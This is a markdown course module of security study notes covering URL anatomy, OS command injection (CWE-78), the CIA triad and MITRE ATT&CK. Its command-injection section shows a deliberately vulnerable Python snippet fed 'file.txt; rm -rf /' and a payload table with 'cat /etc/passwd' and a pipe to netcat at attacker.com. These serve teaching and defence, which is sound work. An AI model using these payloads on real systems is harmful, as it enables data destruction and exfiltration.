# 04 · Data Security, Web Security Fundamentals & Threat Frameworks

> **Module path:** `04-databases-and-backend/04-data-security.md`

---

## Table of Contents

1. [Module 1 — Web Application Security & Anatomy of the Web](#module-1--web-application-security--anatomy-of-the-web)
2. [Module 2 — OS Command Injection (CWE-78)](#module-2--os-command-injection-cwe-78)
3. [Module 8 — Security Models, Frameworks & Threat Analysis](#module-8--security-models-frameworks--threat-analysis)
4. [External References](#external-references)

---

## Module 1 — Web Application Security & Anatomy of the Web

### Key Definitions

| Term | Definition |
|------|-----------|
| **Web Security** | The practice of protecting websites, web applications, and web services from unauthorized access, use, disclosure, disruption, modification, or destruction. |
| **ARPANET** | Precursor to the modern internet (est. 1969); prioritized connectivity and data sharing among researchers using **packet switching**. |
| **Packet Switching** | A method of data transmission where information is broken into small units called **packets** for independent routing. |
| **World Wide Web (Web 1.0)** | Invented by Tim Berners-Lee at CERN in 1989 (first web page 1991); characterized by static HTML pages and basic information retrieval. |
| **Modern Web** | Characterized by interactivity, real-time updates, dynamic elements powered by HTML5, CSS3, and JavaScript frameworks. |
| **OWASP Top 10** | A standard awareness document representing the most critical security risks to web applications. |

---

### Anatomy of a URL

```
https://www.example.com:443/products/shoes?color=red&size=10#reviews
│────│  │───────────────│ │─│ │──────────│ │───────────────│ │──────│
Scheme    Hostname        Port   Path        Query Parameters  Fragment
```

| Component | Symbol | Example | Purpose |
|-----------|--------|---------|---------|
| **Scheme / Protocol** | `://` | `https://` | Rules for browser–server communication |
| **Hostname (Domain)** | — | `www.example.com` | Identifies the server (subdomain + domain + TLD) |
| **Port** | `:` | `:443` | Virtual doorway; 80 = HTTP, 443 = HTTPS |
| **Path** | `/` | `/products/shoes` | Exact folder/file location on the server |
| **Query Parameters** | `?` / `&` | `color=red&size=10` | Extra key=value data sent to the server |
| **Fragment / Anchor** | `#` | `#reviews` | Scrolls to a specific element ID on the page |

---

### Web Evolution Timeline

```
1969 ──── ARPANET (packet switching, 4 nodes)
1989 ──── Tim Berners-Lee proposes the WWW at CERN
1991 ──── First public web page goes live
1990s ─── Web 1.0: Static HTML, read-only content
2000s ─── Web 2.0: Dynamic sites, social media, AJAX
2010s ─── HTML5 / CSS3 / JS Frameworks era begins
Present ── Real-time apps, PWAs, WebAssembly, AI-driven UIs
```

---

## Module 2 — OS Command Injection (CWE-78)

### Key Definitions

| Term | Definition |
|------|-----------|
| **OS Command Injection (CWE-78)** | An attack executing arbitrary commands on the host OS via a vulnerable application that passes unsafe user input to a system shell. |
| **Command Separators** | Special characters used to chain shell commands: `;` `&` `&&` `\|` `\|\|` `%0a` (newline). |
| **Argument Injection** | Subtype where attacker input is used as an *argument* to a fixed, known program. |
| **Command Injection (Subtype)** | Subtype where attacker input *selects which program to run* entirely. |

---

### Core Vulnerability

```
# Vulnerable Python example — NEVER do this:
import os
filename = input("Enter filename: ")
os.system("cat " + filename)   # ← User supplies: "file.txt; rm -rf /"
```

**Attack flow:**
1. Application receives untrusted input (form, cookie, HTTP header).
2. Input is concatenated directly into a shell command string.
3. Command separator (`; && |`) breaks the intended command.
4. Attacker's payload executes with the **privileges of the compromised process**.

---

### Common Attack Payloads

| Separator | Example Payload | Effect |
|-----------|----------------|--------|
| `;` | `file.txt; whoami` | Runs `whoami` after the first command |
| `&&` | `file.txt && cat /etc/passwd` | Runs second command only if first succeeds |
| `\|` | `file.txt \| nc attacker.com 4444` | Pipes output to netcat reverse shell |
| `%0a` | `file.txt%0awhoami` | URL-encoded newline; executes on new line |

---

### Mitigation Strategies

```
┌─────────────────────────────────────────────────────────┐
│                  DEFENSE-IN-DEPTH                        │
│                                                          │
│  1. OUTPUT ENCODING — escape/quote special characters    │
│  2. PARAMETERIZATION — use safe APIs, avoid shell calls  │
│     • C: execl(), execve()  • Python: subprocess list    │
│  3. INPUT VALIDATION — allowlist approach only           │
│  4. LEAST PRIVILEGE — run processes with minimal rights  │
└─────────────────────────────────────────────────────────┘
```

```python
# ✅ Safe Python — subprocess with list args (no shell invocation)
import subprocess
filename = input("Enter filename: ")
result = subprocess.run(["cat", filename], capture_output=True, text=True)
print(result.stdout)
```

> **Primary Rule:** Never pass user-controlled input into a shell string. Use APIs that accept arguments as an **array of strings** instead of a single shell string.

---

## Module 8 — Security Models, Frameworks & Threat Analysis

### Asset Classification

| Type | Examples |
|------|---------|
| **Tangible Assets** | Physical equipment, servers, buildings, hardware |
| **Intangible Assets** | Data, intellectual property, reputation, credentials |

---

### Core Security Vocabulary

| Term | Definition |
|------|-----------|
| **Vulnerability** | A flaw or weakness in system security procedures, software design, configuration, or human behavior. |
| **Threat** | Any circumstance or event with the potential to adversely impact an asset (intentional: hackers, insiders; accidental/natural: errors, power outages). |
| **Risk** | The calculated likelihood and impact of a threat exploiting a vulnerability. |

$$\text{Risk} = \text{Threat} \times \text{Vulnerability} \times \text{Impact}$$

---

### The CIA Triad

```
        ┌─────────────────┐
        │  CONFIDENTIALITY │
        │  (least privilege│
        │   IAM, encryption│
        └────────┬────────┘
                 │
    ┌────────────┴────────────┐
    │                         │
┌───┴──────────┐    ┌─────────┴──────┐
│  INTEGRITY   │    │  AVAILABILITY  │
│  (hashing,   │    │  (clustering,  │
│   digital    │    │   redundancy,  │
│   signatures,│    │   DDoS         │
│   FIM)       │    │   mitigation)  │
└──────────────┘    └────────────────┘
```

| Pillar | Goal | Protection Methods |
|--------|------|--------------------|
| **Confidentiality** | Data accessed only by authorized entities | Least privilege, IAM, encryption |
| **Integrity** | Data accurate, complete, and untampered | Hashing, digital signatures, FIM |
| **Availability** | Timely and reliable access for authorized users | Clustering, redundancy, DDoS mitigation |

---

### Threat Frameworks

#### MITRE ATT&CK

| Concept | Description |
|---------|-------------|
| **Tactics** | The adversary's *goal* or *"Why"* — e.g., Initial Access, Persistence, Exfiltration |
| **Techniques** | The adversary's *method* or *"How"* — e.g., Phishing, Pass-the-Hash |
| **Sub-techniques** | More specific implementations of a technique |

> **MITRE ATT&CK** is a globally accessible, living knowledge base of real-world adversary behaviors, used for threat modeling, detection engineering, and red/blue team planning.

---

## External References

1. [OWASP Top 10](https://owasp.org/www-project-top-ten/) — The definitive web application security risks reference
2. [MITRE ATT&CK Framework](https://attack.mitre.org/) — Adversary tactics and techniques knowledge base
3. [CWE-78: OS Command Injection](https://cwe.mitre.org/data/definitions/78.html) — Authoritative weakness enumeration entry

---

*← Back to [README](../README.md) · Next: [SQL & SQLite](01-sql-and-sqlite.md) →*
